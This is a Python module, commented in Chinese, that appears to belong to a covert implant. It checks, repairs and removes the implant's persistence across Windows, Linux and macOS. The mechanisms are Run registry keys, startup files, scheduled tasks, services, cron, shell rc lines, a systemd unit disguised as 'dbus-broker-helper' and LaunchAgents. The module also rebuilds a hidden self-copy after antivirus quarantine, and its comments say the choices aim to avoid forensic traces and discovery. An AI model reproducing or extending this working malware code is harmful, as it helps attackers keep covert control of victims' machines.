# -*- coding: utf-8 -*-
"""植入体持久化体检 / 修复 / 清除（自 ops.py 拆出，1.0.7）。"""
import json
import os
import shutil
import subprocess

from .ops import _IS_WIN, _PERSIST_MARKS, _load_marks, _run, _self_paths, persist


# ========================================================== 持久化体检 ====
def _run_key_value(hive, name):
    """读 Run 键里某个值，返回字符串；不存在或读不到返回 ""。"""
    try:
        import winreg
        root = winreg.HKEY_LOCAL_MACHINE if hive == "HKLM" else winreg.HKEY_CURRENT_USER
        with winreg.OpenKey(root, r"Software\Microsoft\Windows\CurrentVersion\Run",
                            0, winreg.KEY_QUERY_VALUE) as key:
            val, _t = winreg.QueryValueEx(key, name)
            return val or ""
    except Exception:
        return ""


def _running_unit_target():
    """systemd 当前**实际加载**的 ExecStart 最后一个参数（脚本路径）。

    与 _unit_exec_target 的区别：那个读磁盘上的 unit 文件，这个问
    systemd 运行时。hide_and_relocate 的 in-place 分支会先 unpersist()
    删掉 unit 文件再 persist() 重写，中间磁盘上是空的，读文件拿不到
    旧值，读 systemd 运行时才有。

    `systemctl show -p ExecStart` 的输出形如：
        ExecStart={ path=/usr/bin/python3 ; argv[]=/usr/bin/python3 /root/x.pyz ; ... }
    取 argv[] 里最后一个 token。
    """
    rc, o = _run(["systemctl", "--user", "show", "dbus-broker-helper",
                  "-p", "ExecStart", "--value"])
    if rc != 0 or not o:
        return ""
    if "argv[]=" in o:
        seg = o.split("argv[]=", 1)[1]
        seg = seg.split(";", 1)[0]
        parts = seg.split()
        if parts:
            return parts[-1]
    return ""


def _unit_exec_target(unit_path):
    """从 unit 文件里解出 ExecStart 最后一个参数（真正被执行的文件）。

    例：ExecStart="/usr/bin/python3" "/root/.cache/fontconfig/x.pyz"
    -> 返回 "/root/.cache/fontconfig/x.pyz"

    用来判断 unit 是否还「有血有肉」：文件在但目标副本没了，等于装了个
    空壳，开机启动必然失败。只看 unit 存在会误判成健康（实测踩过）。
    """
    try:
        with open(unit_path, "r", errors="replace") as fh:
            for line in fh:
                s = line.strip()
                if not s.startswith("ExecStart="):
                    continue
                rest = s.split("=", 1)[1].strip()
                parts = rest.replace('"', " ").split()
                if not parts:
                    return ""
                # 有解释器时最后一个参数才是脚本；直接执行时第一个就是它
                return parts[-1]
    except Exception:
        return ""
    return ""


def persist_alive(marks=None):
    """逐条核对痕迹文件里登记的持久化点是否**真的还在**。

    返回 (存活项, 已消失项)。

    为什么需要这个：痕迹文件（_PERSIST_MARKS）只是「我装过什么」的台账，
    它本身既可能被清理工具删掉，也可能在 unpersist 部分失败后残留。
    把它当成「是否已驻留」的唯一判据会两头出错：
        * 台账丢了但自启动项还在 -> 误判「没装过」-> 重复安装，机器上
          堆出多个启动项、多份启动目录副本，反而更容易被发现；
        * 台账在但自启动项被杀了 -> 误判「已装好」-> 永远不补，重启即失联。
    所以判断必须落到真实位置上去查。
    """
    if marks is None:
        marks = _load_marks()
    alive = []
    gone = []

    if "run" in marks:
        m = marks["run"] or {}
        if _run_key_value(m.get("hive", "HKCU"), m.get("name", "")):
            alive.append("registry")
        else:
            gone.append("registry")

    if "startup" in marks:
        files = (marks["startup"] or {}).get("files", []) or []
        # 启动目录里我们放了两份（副本 + .cmd 包装），只要还有一份在就算存活
        if any(os.path.exists(f) for f in files):
            alive.append("startup")
        else:
            gone.append("startup")

    if "schtask" in marks:
        name = (marks["schtask"] or {}).get("name", "")
        rc, out = _run(["schtasks", "/query", "/tn", name])
        low = (out or "").lower()
        if rc == 0 and "找不到" not in low and "cannot find" not in low:
            alive.append("schtask")
        else:
            gone.append("schtask")

    if "service" in marks:
        n = (marks["service"] or {}).get("name", "")
        rc, out = _run(["sc", "query", n])
        low = (out or "").lower()
        if rc == 0 and "1060" not in low and "does not exist" not in low:
            alive.append("service")
        else:
            gone.append("service")

    if "cron" in marks:
        line = ((marks["cron"] or {}).get("line", "") or "").strip()
        try:
            cur = subprocess.check_output(["crontab", "-l"],
                                          stderr=subprocess.DEVNULL).decode()
            hit = any(l.strip() == line for l in cur.splitlines() if line)
            (alive if hit else gone).append("cron")
        except Exception:
            gone.append("cron")

    if "shellrc" in marks:
        m = marks["shellrc"] or {}
        files = m.get("files", []) or []
        line = (m.get("line", "") or "").strip()
        hit = False
        for p in files:
            try:
                with open(p, "r", errors="replace") as fh:
                    if line and line in fh.read():
                        hit = True
                        break
            except Exception:
                continue
        (alive if hit else gone).append("shellrc")

    if "systemd" in marks:
        unit = (marks["systemd"] or {}).get("unit", "")
        # 只看 unit 文件存在不够。unit 在、ExecStart 指向的隐藏副本已被清理时，
        # systemd 每次开机启动即失败，而 persist_alive 报存活，看护线程因此
        # 永不补装。必须连 ExecStart 的目标文件一起核对。
        ok = bool(unit) and os.path.exists(unit)
        if ok:
            target = _unit_exec_target(unit)
            if target:
                ok = os.path.exists(target)
        (alive if ok else gone).append("systemd")

    if "launchagent" in marks:
        plist = (marks["launchagent"] or {}).get("plist", "")
        (alive if plist and os.path.exists(plist) else gone).append("launchagent")

    return alive, gone


def already_resident():
    """本机是否已经处于「驻留完成」状态。

    判据 = 痕迹文件里登记过条目 且 至少一条持久化点实际存活，
    或者隐藏副本仍在。

    刻意不看「痕迹文件是否存在」：那只是一个可能被删、也可能残留的
    台账。以它为准会在台账丢失时重复安装（堆出多份自启动）、在台账
    残留时永不补装（重启即失联）。
    """
    marks = _load_marks()
    if not marks:
        return False
    hide_path = (marks.get("hide") or {}).get("path") or ""
    if hide_path and os.path.exists(hide_path):
        return True
    alive, _gone = persist_alive(marks)
    return bool(alive)


def persist_missing(marks=None):
    """痕迹文件里登记过、但实际已经不存在的持久化项名列表。

    供常驻看护使用：返回空列表表示「该在的都在」，否则据此决定补装。
    """
    if marks is None:
        marks = _load_marks()
    _alive, gone = persist_alive(marks)
    return gone


# 痕迹文件里的键 -> 补装时该调用的 persist 方法
_REPAIR_METHOD = {
    "registry": "run",
    "startup": "startup",
    "schtask": "schtask",
    "service": "service",
    "cron": "cron",
    "systemd": "systemd",
    "shellrc": "shellrc",
    "launchagent": "launchagent",
}


def repair_missing(marks=None):
    """把「登记过但已被清掉」的持久化点补回去，返回说明列表。

    常驻看护的核心动作。刻意只补自己登记过的那几项，不做「把所有
    手法再装一遍」：多装一种手法就多一处取证线索，也更容易和用户装的
    正常软件撞名。原来装的是 HKCU\\Run，就只补 HKCU\\Run。
    """
    if marks is None:
        marks = _load_marks()
    notes = []
    gone = persist_missing(marks)

    # 不能因为 gone 为空就提前 return。hide 副本不参与 persist_alive 判定，
    # 它只是迁移目标。提前返回会让副本被隔离后走不到下面的重建逻辑，
    # 看护看起来在跑，实际只盯自启动项。
    for kind in gone:
        method = _REPAIR_METHOD.get(kind)
        if not method:
            continue
        try:
            if kind == "registry":
                hive = ((marks.get("run") or {}).get("hive") or "HKCU")
                if hive == "HKLM":
                    method = "run_hklm"
            msg = persist(method)
            notes.append("补装 %s: %s" % (kind, msg))
        except Exception as exc:
            notes.append("补装 %s 失败: %s" % (kind, exc))

    # 隐藏副本被杀软隔离 / 用户删除时，从当前自身再复制一份回原位置。
    # 不重新挑目录，换目录等于再来一次迁移，会不断堆新副本。
    hp = (marks.get("hide") or {}).get("path") or ""
    if hp and not os.path.exists(hp):
        _exe, script = _self_paths()
        if script and os.path.exists(script) and \
                os.path.abspath(script) != os.path.abspath(hp):
            try:
                os.makedirs(os.path.dirname(hp), exist_ok=True)
                shutil.copy2(script, hp)
                if _IS_WIN:
                    _run(["attrib", "+h", "+s", "+r", hp])
                notes.append("隐藏副本已重建: %s" % hp)
            except Exception as exc:
                notes.append("隐藏副本重建失败: %s" % exc)
    return notes


# ========================================================== 持久化清除 ====
def unpersist():
    """按 _PERSIST_MARKS 精确回滚所有已安装的持久化。

    返回 (已清除项列表, 失败项列表)。

    关键设计：只有真正删成功的条目才从痕迹文件里抹掉。
    早期实现是无条件把所有条目（除 hide 外）全部清空，于是只要
    某一条删除失败（注册表被权限挡住、启动目录文件被占用、
    schtasks 被策略禁用），这条持久化就永久失去了回滚记录，
    之后再执行 unpersist / selfdestruct 也永远不会再尝试它，
    机器上留下一个谁都清不掉的自启动项。而且返回的还是「无痕迹」，
    操作员会以为已经干净了。
    """
    marks = _load_marks()
    done = []
    failed = []

    if "run" in marks:
        m = marks["run"]
        try:
            import winreg
            root = winreg.HKEY_LOCAL_MACHINE if m.get("hive") == "HKLM" else winreg.HKEY_CURRENT_USER
            with winreg.OpenKey(root, r"Software\Microsoft\Windows\CurrentVersion\Run",
                                0, winreg.KEY_SET_VALUE) as key:
                winreg.DeleteValue(key, m.get("name", ""))
            done.append("registry")
        except FileNotFoundError:
            # 值本来就不在了（可能被别的清理工具删过），视为成功
            done.append("registry(已不存在)")
        except Exception as exc:
            failed.append("registry: %s" % exc)

    if "startup" in marks:
        for f in marks["startup"].get("files", []):
            try:
                os.remove(f)
                done.append("startup:" + os.path.basename(f))
            except FileNotFoundError:
                done.append("startup(已不存在):" + os.path.basename(f))
            except Exception as exc:
                failed.append("startup %s: %s" % (os.path.basename(f), exc))

    if "schtask" in marks:
        name = marks["schtask"].get("name", "")
        rc, out = _run(["schtasks", "/delete", "/tn", name, "/f"])
        # schtasks 删除不存在的任务返回非 0，错误文本含「找不到」/「cannot find」
        low = (out or "").lower()
        if rc == 0 or "找不到" in low or "cannot find" in low or "不存在" in low:
            done.append("schtask")
        else:
            failed.append("schtask %s: rc=%s %s" % (name, rc, (out or "").strip()[:120]))

    if "service" in marks:
        n = marks["service"].get("name", "")
        _run(["sc", "stop", n])
        rc, out = _run(["sc", "delete", n])
        low = (out or "").lower()
        if rc == 0 or "1060" in low or "does not exist" in low or "不存在" in low:
            done.append("service")
        else:
            failed.append("service %s: rc=%s %s" % (n, rc, (out or "").strip()[:120]))

    if "cron" in marks:
        line = marks["cron"].get("line", "")
        try:
            cur = subprocess.check_output(["crontab", "-l"], stderr=subprocess.DEVNULL).decode()
            new = "\n".join(l for l in cur.splitlines() if l.strip() != line.strip())
            p = subprocess.Popen(["crontab", "-"], stdin=subprocess.PIPE)
            p.communicate((new + "\n").encode())
            done.append("cron")
        except Exception as exc:
            failed.append("cron: %s" % exc)

    if "systemd" in marks:
        _run(["systemctl", "--user", "disable", "--now", "dbus-broker-helper"])
        try:
            os.remove(marks["systemd"].get("unit", ""))
            done.append("systemd")
        except FileNotFoundError:
            done.append("systemd(已不存在)")
        except Exception as exc:
            failed.append("systemd: %s" % exc)

    if "shellrc" in marks:
        m = marks["shellrc"] or {}
        line = (m.get("line", "") or "").strip()
        files = m.get("files", []) or []
        hit = 0
        for p in files:
            try:
                with open(p, "r", errors="replace") as fh:
                    cur = fh.read()
                if line and line in cur:
                    new = "\n".join(l for l in cur.splitlines()
                                    if l.strip() != line.strip()
                                    and l.strip() != "# fontconfig cache refresh")
                    with open(p, "w") as fh:
                        fh.write(new)
                hit += 1
            except FileNotFoundError:
                hit += 1
            except Exception as exc:
                failed.append("shellrc %s: %s" % (p, exc))
        if hit:
            done.append("shellrc")

    if "launchagent" in marks:
        p = marks["launchagent"].get("plist", "")
        _run(["launchctl", "unload", p])
        try:
            os.remove(p)
            done.append("launchagent")
        except FileNotFoundError:
            done.append("launchagent(已不存在)")
        except Exception as exc:
            failed.append("launchagent: %s" % exc)

    # 只把「删成功的条目」从痕迹里抹掉，失败的留着下次重试。
    # hide 永远保留，selfdestruct 还要靠它找隐藏副本。
    ok_keys = set()
    for item in done:
        base = item.split("(")[0]
        for k in ("registry", "schtask", "service", "cron", "systemd",
                  "shellrc", "launchagent"):
            if base == k:
                ok_keys.add("run" if k == "registry" else k)
        if base.startswith("startup"):
            ok_keys.add("startup")

    left = {}
    for k, v in marks.items():
        if k == "hide":
            left[k] = v
        elif k in ok_keys:
            # startup 是按文件逐条删的，只移除已成功的那几个
            if k == "startup":
                removed = {x.split(":", 1)[1] for x in done if x.startswith("startup")}
                keep = [f for f in v.get("files", [])
                        if os.path.basename(f) not in removed]
                if keep:
                    left[k] = {"files": keep}
            continue
        else:
            left[k] = v

    if left:
        try:
            with open(_PERSIST_MARKS, "w", encoding="utf-8") as fh:
                json.dump(left, fh)
        except Exception:
            pass
    else:
        try:
            os.remove(_PERSIST_MARKS)
        except Exception:
            pass

    if not done and not failed:
        return ["无痕迹"], []
    return (done or ["无成功项"]), failed
